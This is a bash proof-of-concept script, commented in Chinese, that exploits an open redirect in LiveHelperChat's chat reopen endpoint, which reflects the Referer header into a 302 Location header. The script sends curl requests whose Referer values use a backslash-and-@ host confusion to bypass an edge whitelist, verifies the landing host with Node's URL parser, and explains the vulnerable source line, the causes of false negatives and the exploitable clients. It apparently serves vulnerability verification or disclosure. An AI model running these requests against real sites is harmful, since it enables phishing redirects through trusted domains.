#!/usr/bin/env bash
# LiveHelperChat /index.php/chat/reopen/{chat_id}/{hash} 反射 Referer → 开放重定向
# 前置：curl（能自定义 Referer）；chat_id/hash 可任意填，不存在即进入跳转分支。
set -u
H='https://<livechat-host>'                 # 例：https://livechat.example.com
B='<边缘 Referer 白名单内的品牌域>'          # 例：www.example.com
A='<外部标记域>'                             # 例：zzq-oob.invalid（无需真实可达）

req() { curl -sk --noproxy '*' -o /dev/null -D - "$@" | grep -iE '^(HTTP/|location:)'; }

echo '=== 0) 基线：不带 Referer（期望 302 + location 为空） ==='
req "$H/index.php/chat/reopen/1/zzq"

echo '=== 1) 阴性对照：裸外部 Referer（有白名单时期望 503/403） ==='
req -H "Referer: https://$A/" "$H/index.php/chat/reopen/1/zzq"

echo '=== 2) 绕过：反斜杠 + @（期望 302 + location 原样含 '$A'） ==='
req -H "Referer: https://$A\\@$B/" "$H/index.php/chat/reopen/1/zzq"

echo '=== 3) 同型变形（任一 302 到外部域即成立） ==='
req -H "Referer: https://$A\\\\@$B/" "$H/index.php/chat/reopen/1/zzq"   # 双反斜杠
req -H "Referer: http://$A\\@$B/"    "$H/index.php/chat/reopen/1/zzq"   # http scheme
req -H "Referer: https://$A\\$B/"    "$H/index.php/chat/reopen/1/zzq"   # 无反斜杠分隔的 @

echo '=== 4) 浏览器落地域判定（关键，curl 302 只算强证据） ==='
node -e "const u=new URL('https://$A\\\\@$B/');console.log(u.href, u.hostname)"
# 期望输出 hostname=$A，即浏览器会把 Location 解析到外部域

# ---------------------------------------------------------------------------
# 原理 / 源码依据
#   modules/lhchat/reopen.php 失败分支：
#       header('Location: '.$_SERVER['HTTP_REFERER']);
#   modules/lhchat/module.php：reopen 视图无 functions 权限项 ⇒ 匿名可达，且不写会话状态。
#
# 白名单绕过原理（服务端/边缘 vs 浏览器 解析差异）
#   服务端（边缘 Referer 校验）按非 WHATWG 解析器判断 host：
#       https://<A>\@<B>/  ⇒ userinfo=<A>\，host=<B> ⇒ 白名单放行
#   Location 原样回显该串，Chromium/WHATWG 把反斜杠当 authority 终止符：
#       authority=<A>，path=/@<B>/  ⇒ 真实落地域 = <A>
#
# 成立判据
#   · 302 + location 原样包含外部域（非白名单域重写），且 WHATWG 解析 hostname=外部域；
#   · 页面若做二次跳转/落地页，需再看最终 URL。
#
# 失败/假阴性常见原因
#   1) HTTP 客户端把 Referer 里的反斜杠归一化（真实浏览器、部分 SDK/HTTP 库）→ 拿不到外部域；
#      必须发原始字节 '\'（或 --path-as-is 之外的原始 header）。
#   2) 用 %5C 编码代替原始反斜杠 → 服务端 302 了，但 Location 里是 %5C，浏览器解析 host 仍为白名单域，不可利用。
#   3) 本机有系统代理/TUN，未加 --noproxy '*'，拿到的是边缘 503/挑战页而被判"无此问题"。
#   4) chat_id/hash 恰好有效 → 进入正常会话视图而不跳转；换随机值重试。
#   5) 边缘白名单放行的是精确主机串（如只放 livechat.*、www.*），换 B 需实测哪一个是放行的。
#
# 影响边界
#   服务端确定性地把 302 目标设为调用方提供的绝对外部 URL（站内白名单可绕过），
#   属开放重定向 / 可信域跳板；真实浏览器自行导航时受 Referer 归一化限制，
#   可利用面为链接预览器、爬虫、邮件/IM 网关、移动端 WebView、可自定义头的服务端客户端。